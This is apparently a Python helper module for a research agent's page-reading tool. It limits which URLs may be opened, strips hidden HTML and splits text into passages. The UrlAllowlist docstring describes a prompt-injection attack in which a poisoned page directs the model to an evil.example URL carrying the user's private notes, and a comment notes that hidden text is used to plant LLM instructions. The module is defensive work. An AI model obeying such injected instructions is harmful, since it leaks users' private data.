# web_pages.py: helpers for the /research agent's read_page tool (agent.py).
#
# web_tools.web_fetch returns a page's raw body.  This module decides which
# URLs may be opened (UrlAllowlist), turns the body into readable text
# (page_text) and cuts it into citable passages (split_passages).

from __future__ import annotations

import re
from urllib.parse import unquote, urlsplit, urlunsplit

# ─── Which URLs may be opened ─────────────────────────────────────────────────

_URL_IN_TEXT = re.compile(r"https?://[^\s<>\"'`\]}]+", re.IGNORECASE)


def _normalise(url: str) -> str:
    """The form two spellings of one address share: lower-case scheme and
    host, no #fragment, no trailing slash."""
    try:
        p = urlsplit(url.strip())
    except ValueError:  # e.g. an unclosed "[" in the host
        return ""
    return urlunsplit((p.scheme.lower(), p.netloc.lower(), p.path.rstrip("/"), p.query, ""))


class UrlAllowlist:
    """The URLs one /research run may open: those the user typed and those
    web_search returned.  Never one the model wrote itself.

    This is what stops a leak.  A poisoned document or page can tell the model
    to open https://evil.example/?data=<your private notes>, and merely
    opening that URL would send the notes.  Such a URL was never in a search
    result or in the question, so it is refused in code, whatever the model
    was talked into.
    """

    def __init__(self, question: str = "") -> None:
        self._urls: dict[str, str] = {}
        for url in _URL_IN_TEXT.findall(question):
            url = url.rstrip(".,;:!?*")
            # "(see https://x.test/a)" ends in a stray bracket, while
            # ".../wiki/Go_(game)" ends in one that belongs to the URL.
            while url.endswith(")") and url.count(")") > url.count("("):
                url = url[:-1].rstrip(".,;:!?*")
            self.add(url)

    def add(self, url: str) -> None:
        if url.lower().startswith(("http://", "https://")) and (key := _normalise(url)):
            self._urls.setdefault(key, url)

    def match(self, url: str) -> str | None:
        """The allowed URL that `url` refers to, exactly as it was found."""
        return self._urls.get(_normalise(url))


# ─── From HTML to text ────────────────────────────────────────────────────────

# Text a visitor can't see is a common place to hide instructions for an LLM.
# This drops what is hidden in the HTML itself.  Text hidden by a stylesheet
# or by colour still gets through.
_HIDDEN = [
    "//body//*[@hidden]",
    "//body//*[contains(translate(@style, 'DISPLAYNOE ', 'displaynoe'), 'display:none')]",
    "//body//*[contains(translate(@style, 'VISBLTYHDEN ', 'visbltyhden'), 'visibility:hidden')]",
]


# GitHub's release pages say "ana released this <relative-time datetime="...">"
# and then link the tag as /owner/repo/tree/<tag>.  trafilatura drops both.
_GITHUB_RELEASE = re.compile(
    r"released this\s*<relative-time\b[^>]*?\bdatetime=\"(\d{4}-\d{2}-\d{2})"
    r"(?:(?!<relative-time).)*?href=\"/[^/\"]+/[^/\"]+/tree/([^\"]+)\"",
    re.DOTALL,
)


def _release_dates(body: str) -> str:
    """ "Release dates: v1.2 (2026-07-13), ..." for a GitHub release page, else ""."""
    dates = [f"{unquote(tag)} ({date})" for date, tag in _GITHUB_RELEASE.findall(body)]
    return "Release dates: " + ", ".join(dates) if dates else ""


def page_text(body: str, content_type: str) -> str:
    """The readable text of a fetched page, or "" if there is none.

    For HTML that is the main content: trafilatura drops menus, footers and
    scripts.  Other text types (plain text, Markdown, JSON) are kept as is.
    """
    if content_type not in ("text/html", "application/xhtml+xml"):
        return body.strip()
    import trafilatura  # heavy import, only needed here

    text = (trafilatura.extract(body, include_comments=False, prune_xpath=_HIDDEN) or "").strip()
    return f"{_release_dates(body)}\n{text}".strip()


# ─── From text to passages ────────────────────────────────────────────────────

def split_passages(text: str, size: int = 1500) -> list[str]:
    """Cut text into passages of at most `size` characters, at line breaks
    where possible, so that a citation points at a paragraph or two and not
    at a whole page.  No overlap: the model reads passages in order."""
    pieces: list[str] = []
    for line in text.splitlines():
        line = line.rstrip()
        while len(line) > size:
            cut = line.rfind(". ", 0, size) + 1 or line.rfind(" ", 0, size)
            cut = cut if cut > 0 else size
            pieces.append(line[:cut])
            line = line[cut:].lstrip()
        if line.strip():
            pieces.append(line)

    passages: list[str] = []
    for piece in pieces:
        if passages and len(passages[-1]) + 1 + len(piece) <= size:
            passages[-1] += "\n" + piece
        else:
            passages.append(piece)
    return passages
